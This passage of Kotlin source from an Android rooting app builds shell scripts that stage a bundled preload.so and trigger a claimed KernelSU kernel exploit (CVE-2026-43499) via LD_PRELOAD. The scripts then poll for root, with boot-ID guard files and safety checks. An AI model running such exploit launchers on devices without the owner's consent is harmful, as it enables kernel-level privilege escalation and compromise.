        append("if _dw_is_preboot \"\$pf\"; then rm -f \"\$pf\" 2>/dev/null; else printf 'INVALID=%s\\n' \"\$pf\"; fi; ")
        append("else printf 'ATTEMPT=%s\\n' \"\$val\"; ")
        append("if _dw_is_uuid \"\$bid\" && [ \"\$val\" != \"\$bid\" ]; then rm -f \"\$pf\" 2>/dev/null; fi; ")
        append("fi; fi; fi; done")
    }

    internal fun evaluateKsupGuardCheck(result: ShellResult): KsupGuardVerdict {
        if (result.timedOut || result.exitCode != 0) return KsupGuardVerdict.BLOCKED_CHECK_ERROR
        var bootId = ""
        val attempts = ArrayList<String>()
        var hasSuspicious = false
        for (rawLine in result.stdout.lineSequence()) {
            val line = rawLine.trimEnd('\r')
            when {
                line.startsWith("BOOT=") -> bootId = line.substring(5).trim()
                line.startsWith("UNREADABLE=") || line.startsWith("EMPTY=") || line.startsWith("INVALID=") ->
                    hasSuspicious = true
                line.startsWith("ATTEMPT=") -> {
                    val v = line.substring(8).trim()
                    if (!isValidBootId(v)) hasSuspicious = true else attempts.add(v)
                }
            }
        }
        if (hasSuspicious) return KsupGuardVerdict.BLOCKED_ATTEMPTED
        if (attempts.isEmpty()) return KsupGuardVerdict.CLEAR
        if (!isValidBootId(bootId)) return KsupGuardVerdict.BLOCKED_ATTEMPTED
        if (attempts.any { it.equals(bootId, ignoreCase = true) }) return KsupGuardVerdict.BLOCKED_ATTEMPTED
        return KsupGuardVerdict.CLEAR
    }

    /** 仅检查本应用外部目录是否存在 KernelSU Preload 本次开机尝试护栏，供离线时决定是否放行打开恢复弹层与展示重启提示。 */
    internal fun hasLocalKsupGuardFile(ctx: Context): Boolean {
        val guardFile = runCatching { ksupGuardFile(ctx) }.getOrDefault(KSUP_GUARD_FALLBACK)
        if (guardFile == KSUP_GUARD_FALLBACK) return false
        return runCatching { File(guardFile).exists() }.getOrDefault(false)
    }

    /**
     * 供「恢复系统状态」探测当前开机是否尝试过 KernelSU Preload（失败尝试可能残留污染内核状态、同一开机禁止再次触发）：
     * - Shell 通道就绪时通过 shell 同时检查外部目录与回退路径（含 boot_id 对比与已跨重启旧护栏清理）；
     * - Shell 通道未就绪时在本地只读检查外部目录的护栏文件与 /proc/sys/kernel/random/boot_id；
     * - 无法可靠判断时返回 BLOCKED_CHECK_ERROR，调用方需 fail-closed 标为 uncertain 而不是「系统干净」。
     */
    internal suspend fun checkKsupGuardState(ctx: Context, backend: ShellBackend, shellReady: Boolean): KsupGuardVerdict {
        val guardFile = runCatching { ksupGuardFile(ctx) }.getOrDefault(KSUP_GUARD_FALLBACK)
        if (shellReady) {
            val res = try {
                backend.exec(buildKsupGuardCheckCmd(guardFile), 10_000L)
            } catch (e: CancellationException) {
                throw e
            } catch (_: Throwable) {
                return KsupGuardVerdict.BLOCKED_CHECK_ERROR
            }
            return evaluateKsupGuardCheck(res)
        }
        // 无 Shell 时若连外部目录也不可用（退回 /data/local/tmp 回退路径），App 沙箱无法可靠探测，按 fail-closed 返回检查失败。
        if (guardFile == KSUP_GUARD_FALLBACK) return KsupGuardVerdict.BLOCKED_CHECK_ERROR
        val f = File(guardFile)
        if (!f.exists()) return KsupGuardVerdict.CLEAR
        if (!f.isFile || !f.canRead()) {
            if (isLocalFilePreboot(f)) {
                runCatching { f.delete() }
                return KsupGuardVerdict.CLEAR
            }
            return KsupGuardVerdict.BLOCKED_ATTEMPTED
        }
        val saved = runCatching { f.readText().trim() }.getOrElse { return KsupGuardVerdict.BLOCKED_ATTEMPTED }
        // 只有「合法 UUID 且明确不等于当前合法 boot_id」或「异常标记 mtime 明确早于本次开机」才允许清理并判 CLEAR。
        if (!isValidBootId(saved)) {
            if (isLocalFilePreboot(f)) {
                runCatching { f.delete() }
                return KsupGuardVerdict.CLEAR
            }
            return KsupGuardVerdict.BLOCKED_ATTEMPTED
        }
        val bootId = runCatching { File("/proc/sys/kernel/random/boot_id").readText().trim() }.getOrDefault("")
        if (!isValidBootId(bootId)) return KsupGuardVerdict.BLOCKED_ATTEMPTED
        if (saved.equals(bootId, ignoreCase = true)) return KsupGuardVerdict.BLOCKED_ATTEMPTED
        runCatching { f.delete() }
        return KsupGuardVerdict.CLEAR
    }

    private suspend fun prepareKsupreload(
        ctx: Context,
        backend: ShellBackend,
        nativeDir: String,
        local: DeviceInfo,
        logDir: String,
        guardFile: String,
        log: (String, LogLevel) -> Unit,
    ): EngineLaunch? {
        val tag = AcquireEngine.KSUPRELOAD.label
        // 当前 Shell 通道本身已是 uid 0（如 Shizuku / Shevery Root 模式）时绝不能再触发内核漏洞利用：
        // 此时并不需要本引擎，触发只会增加不必要的内核污染风险。读不到 uid 时 fail-closed 拒绝启动。
        val uidProbe = try {
            backend.exec("id -u", 5_000L)
        } catch (e: CancellationException) {
            throw e
        } catch (_: Throwable) {
            null
        }
        if (uidProbe == null || uidProbe.timedOut || uidProbe.exitCode != 0) {
            log("[$tag] 无法确认 Shell 通道当前 uid，为防已是 Root 时误触发内核利用已拒绝启动", LogLevel.ERROR)
            return null
        }
        val uid = uidProbe.stdout.trim().toIntOrNull()
        if (uid == null) {
            log("[$tag] Shell 通道 uid 输出异常（${uidProbe.stdout.trim().take(40)}），为防已是 Root 时误触发内核利用已拒绝启动", LogLevel.ERROR)
            return null
        }
        if (uid == 0) {
            log("[$tag] 当前 Shell 通道已是 root（uid=0），无需触发内核利用；请直接使用 Root shell，或改用 DirtyWrap 内置等引擎", LogLevel.ERROR)
            return null
        }
        val indexText = runCatching { readAsset(ctx, "engines/ksupreload/index.json") }.getOrNull()
        if (indexText.isNullOrBlank()) {
            log("[$tag] 缺少打包的目标索引 engines/ksupreload/index.json", LogLevel.ERROR)
            return null
        }
        val targets = parseKsupIndex(indexText)
        if (targets.isEmpty()) {
            log("[$tag] 目标索引为空或损坏，拒绝启动", LogLevel.ERROR)
            return null
        }
        // 优先经 Shell 读取系统真实 ro.build.fingerprint（避免应用层 Build.FINGERPRINT 被 Hook 篡改），
        // 读不到时回退本地 Build.FINGERPRINT。
        val shellFp = try {
            backend.exec("getprop ro.build.fingerprint", 5_000L)
                .takeIf { !it.timedOut && it.exitCode == 0 }
                ?.stdout?.lineSequence()?.firstOrNull()?.trim().orEmpty()
        } catch (e: CancellationException) {
            throw e
        } catch (_: Throwable) {
            ""
        }
        val fp = shellFp.ifEmpty { local.fingerprint.trim() }
        val target = matchKsupTarget(targets, fp)
        if (target == null) {
            log("[$tag] 没有匹配本机指纹（${fp.ifEmpty { "读不到" }}）的预编译目标；本引擎只做精确指纹匹配，不按设备代号盲跑（上游另有 30 个参考目标源码缺失无法编译，beryl / rodin 指纹未知，duchamp 指纹疑似模板拼接无法核实，均未随包）", LogLevel.ERROR)
            return null
        }
        log("[$tag] 指纹精确命中：${target.target}（${target.variant}）", LogLevel.INFO)
        // 复用项目统一的 SukiSU-Nova ksud（jniLibs/arm64-v8a/libdwksud.so，与 libdwroot.so 内嵌者同源）：
        // 它支持上游同一套 `late-load --allow-shell --package-name` 启动方式，并保留管理页
        // manager add/set-enabled、zygisk（NyaZygisk）等子命令及 android17-6.18 内核模块。
        val ksudSrc = File(nativeDir, "libdwksud.so")
        val preloadSrc = File(nativeDir, target.lib)
        if (!ksudSrc.isFile || !preloadSrc.isFile) {
            log("[$tag] 缺少打包的引擎库（${ksudSrc.name} / ${preloadSrc.name}）", LogLevel.ERROR)
            return null
        }
        val ksudDst = "$KSUP_HOME/ksud"
        val preloadDst = "$KSUP_HOME/preload.so"
        val copied = backend.exec(
            "rm -rf " + q(KSUP_HOME) + "; mkdir -p " + q(KSUP_HOME) + " || exit 1; " +
                "cp " + q(ksudSrc.absolutePath) + " " + q(ksudDst) + " && cp " + q(preloadSrc.absolutePath) + " " + q(preloadDst) +
                " && chmod 755 " + q(ksudDst) + " " + q(preloadDst) +
                " && [ -s " + q(ksudDst) + " ] && [ -s " + q(preloadDst) + " ]",
            30_000L,
        )
        if (copied.timedOut || copied.exitCode != 0) {
            log("[$tag] 暂存 preload.so / ksud 失败（${copied.stderr.trim().take(200)}）", LogLevel.ERROR)
            return null
        }
        return EngineLaunch(
            engine = AcquireEngine.KSUPRELOAD,
            command = buildKsupreloadCommand(guardFile, logDir),
            successExitCodes = setOf(0, 6),
        )
    }

    internal fun buildKsupreloadCommand(guardFile: String, logDir: String): String {
        val w = q(KSUP_HOME)
        val klog = q("$KSUP_HOME/ksud.preload.log")
        val primary = guardFile.ifBlank { KSUP_GUARD_FALLBACK }
        val primaryDir = primary.substringBeforeLast('/', "")
        val sb = StringBuilder(2800)
        sb.append("_dw_wait1() { sleep 1 >/dev/null 2>&1 & _dw_sp=\$!; wait \"\$_dw_sp\" 2>/dev/null; _dw_sp=''; }; ")
        // libdwksud.so 的 late-load 由 preload.so 的安装子进程（comm="ll_ksud_inst"）以 setsid 后台拉起
        // （argv[0]="ksud"，cmdline 形如 "ksud late-load --allow-shell --package-name com.dirtywrap.app"），
        // toybox 退出后 ll_ksud_inst 可能尚未 exec ksud，或 ksud 仍在安装 /data/adb/ksud、提取内置模块。
        // 先用零 fork 的 shell 内建 read 过滤 /proc/<pid>/comm（命中 ll_ksud_inst 直接视为存活；否则仅放行 ksud），
        // 避免在真机几百个进程上逐个 fork tr 拖慢 SIGTERM 退出与轮询；再对 ksud 读 cmdline 并锚定开头，
        // 杜绝误匹配包含脚本正文的 sh -c / 子 shell。
        sb.append("_dw_ksud_alive() { for _dw_kd in /proc/[0-9]*; do [ \"\$_dw_kd\" = \"/proc/\$\$\" ] && continue; ")
            // 重定向按从左到右求值：必须把 `< file` 放进整个 `{ ...; } 2>/dev/null` 里，
            // 否则 SELinux 拒绝读取 /proc/<pid>/comm|cmdline 时 sh 的报错会在 2>/dev/null 生效前打到 stderr 刷屏。
            .append("_dw_cm=''; { read -r _dw_cm < \"\$_dw_kd/comm\"; } 2>/dev/null || continue; ")
            .append("[ \"\$_dw_cm\" = ll_ksud_inst ] && return 0; ")
            .append("[ \"\$_dw_cm\" = ksud ] || continue; ")
            .append("_dw_kc=\$( { tr '\\0' ' ' < \"\$_dw_kd/cmdline\"; } 2>/dev/null ) || continue; ")
            .append("case \"\$_dw_kc\" in 'ksud late-load '*").append(MANAGER_PKG).append("*|")
            .append(q("$KSUP_HOME/ksud late-load ")).append('*').append(MANAGER_PKG).append("*) return 0 ;; esac; done; return 1; }; ")
        sb.append("_dw_clean() { if [ -n \"\$_DW_CLEANED\" ]; then return 0; fi; _DW_CLEANED=1; ")
        sb.append("[ -n \"\$_dw_sp\" ] && kill \"\$_dw_sp\" 2>/dev/null; ")
        if (logDir.isNotEmpty()) {
            sb.append("if [ -d ").append(q(logDir)).append(" ] && [ -f ").append(klog).append(" ]; then cp ").append(klog).append(' ')
                .append(q("$logDir/ksupreload-ksud.log")).append(" 2>/dev/null; fi; ")
        }
        // 后台 preload（toybox）或它拉起的 ksud late-load 仍在跑时绝不删其 LD_PRELOAD 库 / KSUD_DST / 日志：
        // ksud 安装自身时读 /proc/self/exe 会变成 ".../ksud (deleted)" 导致复制失败；仅删 KSUP_HOME 并 rmdir 父目录，
        // 不误删保留中的 uhidroot / lspriv / chillet 目录。
        sb.append("if [ -n \"\$tp\" ] && kill -0 \"\$tp\" 2>/dev/null; then return 0; fi; ")
        sb.append("if _dw_ksud_alive; then return 0; fi; ")
        sb.append("rm -rf ").append(w).append(" 2>/dev/null; rmdir ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null; }; ")
        sb.append("trap _dw_clean 0; trap '_dw_clean; exit 130' INT; trap '_dw_clean; exit 143' TERM; trap '_dw_clean; exit 129' HUP; ")
        sb.append("cd ").append(w).append(" || { echo \"[ksupreload] cd failed\"; exit 1; }; ")
        sb.append("[ -x ").append(q("$KSUP_HOME/ksud")).append(" ] && [ -r ").append(q("$KSUP_HOME/preload.so"))
            .append(" ] || { echo \"[ksupreload] stage files missing or unreadable\"; exit 1; }; ")
        // 启动前先写本次开机护栏（fail-closed）：写不进就不触发，避免无护栏运行后无法阻止同开机重复触发。
        sb.append("_dw_bid=\$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        sb.append("printf '%s\\n' \"\$_dw_bid\" | grep -qE ").append(q(SHELL_UUID_REGEX))
            .append(" || { echo \"[ksupreload] 读不到合法 boot_id，已中止（退出码=7）\"; exit 7; }; ")
        sb.append("_dw_wrote=0; { ")
        if (primaryDir.isNotEmpty()) sb.append("mkdir -p ").append(q(primaryDir)).append(" && ")
        sb.append("printf '%s\\n' \"\$_dw_bid\" > ").append(q(primary)).append("; } 2>/dev/null && _dw_wrote=1; ")
        if (primary != KSUP_GUARD_FALLBACK) {
            sb.append("if [ \"\$_dw_wrote\" = 0 ]; then { printf '%s\\n' \"\$_dw_bid\" > ")
                .append(q(KSUP_GUARD_FALLBACK)).append("; } 2>/dev/null && _dw_wrote=1; fi; ")
        }
        // 写护栏中途失败（如磁盘满在 > 创建出 0 字节/截断文件后写入报错）时，清掉可能残留的半成品，
        // 否则下次校验会把它当成「本次开机已尝试」的 EMPTY/损坏标记而白锁死整次开机（尽管 preload 从未运行）。
        sb.append("[ \"\$_dw_wrote\" = 1 ] || { rm -f ").append(q(primary)).append(' ').append(q(KSUP_GUARD_FALLBACK))
            .append(" 2>/dev/null; echo \"[ksupreload] 无法写入本次开机尝试护栏，已中止（退出码=7）\"; exit 7; }; ")
        sb.append("rm -f ").append(klog).append("; ")
        // 仿 UHIDRoot late-load.sh：KernelSU 的 selinux_hide 只在加载时 selinux_state.status_page 已存在才构建 fake status，
        // 该页在首次打开时懒分配，故触发前先读一次 /sys/fs/selinux/status 预热，避免 "status_page not exist" 后本 boot 不再重试。
        sb.append("cat /sys/fs/selinux/status >/dev/null 2>&1 || true; ")
        sb.append("echo \"[ksupreload] 触发 CVE-2026-43499 KernelSU late-load（preload.so + libdwksud.so）…\"; ")
        sb.append("LD_PRELOAD=").append(q("$KSUP_HOME/preload.so"))
            .append(" KSUD_DST=").append(q("$KSUP_HOME/ksud"))
            .append(" KSUD_LOG=").append(klog)
            .append(" KSUD_PACKAGE=").append(q(MANAGER_PKG))
            .append(" KSUD_SKIP_WRITE=1 KSUD_LATE_LOAD=1 KSUD_ALLOW_SHELL=1 KSUD_STAGE_EARLY=0")
            .append(" /system/bin/toybox id 2>&1 & tp=\$!; wait \"\$tp\"; rc=\$?; tp=''; ")
        sb.append("echo \"[ksupreload] preload 进程已退出（rc=\${rc}），合并轮询 KernelSU 模块与 su 实测…\"; ")
        // 合并轮询（每轮 1s、最多 30 轮）：每轮先看 /proc/modules 的 kernelsu，再实测 su；su 返回 uid=0 立即成功
        // （/proc/modules 可能因 SELinux 不可读，不强制依赖）。toybox 退出码 0 不可信、不能当成功；
        // 但 preload 进程本身 rc!=0 且后台 ksud late-load 也未存活时，给 1 轮宽限即提前失败，不盲等 30s。
        sb.append("mod=0; ok=0; i=0; _id=''; while [ \"\$i\" -lt 30 ]; do ")
            .append("if [ \"\$mod\" -ne 1 ] && grep -q '^kernelsu ' /proc/modules 2>/dev/null; then mod=1; fi; ")
            .append("_id=\$(/system/bin/su -c id 2>/dev/null); ")
            .append("case \"\$_id\" in *'uid=0('*'u:r:ksu:s0'*|*'uid=0('*'u:r:su:s0'*) ok=1; break ;; esac; ")
            .append("if [ \"\$rc\" -ne 0 ] && [ \"\$i\" -ge 1 ] && ! _dw_ksud_alive; then break; fi; ")
            .append("i=\$((i + 1)); _dw_wait1; done; ")
        // 给后台 ksud late-load 最多 15s 完成安装（install 自身、提取模块）并退出，再做最终复测与回显完整日志；
        // 若 15s 内仍未退出，_dw_clean 中的 _dw_ksud_alive 检查会保留 KSUP_HOME，避免删掉它正在使用的文件。
        sb.append("if [ \"\$ok\" -ne 1 ] && _dw_ksud_alive; then ")
            .append("echo \"[i] [ksupreload] 后台 ksud late-load 仍在运行，等待其完成并复测…\"; fi; ")
        sb.append("j=0; while _dw_ksud_alive && [ \"\$j\" -lt 15 ]; do j=\$((j + 1)); _dw_wait1; done; ")
        sb.append("if [ \"\$ok\" -ne 1 ]; then ")
            .append("if [ \"\$mod\" -ne 1 ] && grep -q '^kernelsu ' /proc/modules 2>/dev/null; then mod=1; fi; ")
            .append("_id=\$(/system/bin/su -c id 2>/dev/null); ")
            .append("case \"\$_id\" in *'uid=0('*'u:r:ksu:s0'*|*'uid=0('*'u:r:su:s0'*) ok=1 ;; esac; fi; ")
        sb.append("if [ -s ").append(klog).append(" ] && [ -r ").append(klog).append(" ]; then ")
            .append("echo \"[i] ksud.preload.log 尾部：\"; tail -n 60 ").append(klog).append(" 2>/dev/null; fi; ")
        sb.append("if [ \"\$ok\" -eq 1 ]; then echo \"[ksupreload] KSU_READY \$_id\"; exit 0; fi; ")
        sb.append("if [ \"\$mod\" -eq 1 ]; then ")
            .append("echo \"[warn] [ksupreload] KernelSU 已加载，但 shell 侧 su 尚未返回 uid=0（若开启了「限制 shell」，将由 App 侧继续实测；退出码=6）\"; ")
            .append("exit 6; fi; ")
        sb.append("if [ \"\$rc\" -ne 0 ]; then ")
            .append("echo \"[ksupreload] preload 进程异常退出（rc=\${rc}），且未检测到 kernelsu 模块、su 实测也未通过：预加载失败；本次开机已记录尝试，禁止再次触发，请重启手机后再试（退出码=4）\"; exit 4; fi; ")
        sb.append("echo \"[ksupreload] 30s 内未检测到 kernelsu 模块且 su 实测未通过：预加载失败；本次开机已记录尝试，禁止再次触发，请重启手机后再试（退出码=4）\"; exit 4")
        return sb.toString()
    }

    // ───────────────────────── 工具函数 ─────────────────────────

    private fun readAsset(ctx: Context, path: String): String =
        ctx.assets.open(path).use { String(it.readBytes(), Charsets.UTF_8) }

    private suspend fun writeRemoteText(backend: ShellBackend, path: String, text: String, mode: String): Boolean {
        val dir = path.substringBeforeLast('/')
        val payload = if (text.endsWith("\n")) text else "$text\n"
        val expectedBytes = payload.toByteArray(Charsets.UTF_8).size
        val cmd = "mkdir -p " + q(dir) + " || exit 1; rm -f " + q(path) + " || exit 1; cat > " + q(path) + " <<'DW_ENGINE_TEXT_EOF' || exit 1\n" +
            payload +
            "DW_ENGINE_TEXT_EOF\nchmod " + mode + " " + q(path) + " && [ \$(stat -c %s " + q(path) + " 2>/dev/null) -eq " + expectedBytes + " ]"
        val r = backend.exec(cmd, 20_000L)
        return !r.timedOut && r.exitCode == 0
    }

    private suspend fun writeRemoteBase64(backend: ShellBackend, path: String, bytes: ByteArray, mode: String): Boolean {
        val dir = path.substringBeforeLast('/')
        val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
        val cmd = "mkdir -p " + q(dir) + " || exit 1; rm -f " + q(path) + " || exit 1; base64 -d > " + q(path) +
            " <<'DW_ENGINE_B64_EOF' || exit 1\n" + b64 + "\nDW_ENGINE_B64_EOF\n" +
            "chmod " + mode + " " + q(path) + " && [ \$(stat -c %s " + q(path) + " 2>/dev/null) -eq " + bytes.size + " ]"
        val r = backend.exec(cmd, 20_000L)
        return !r.timedOut && r.exitCode == 0
    }
}
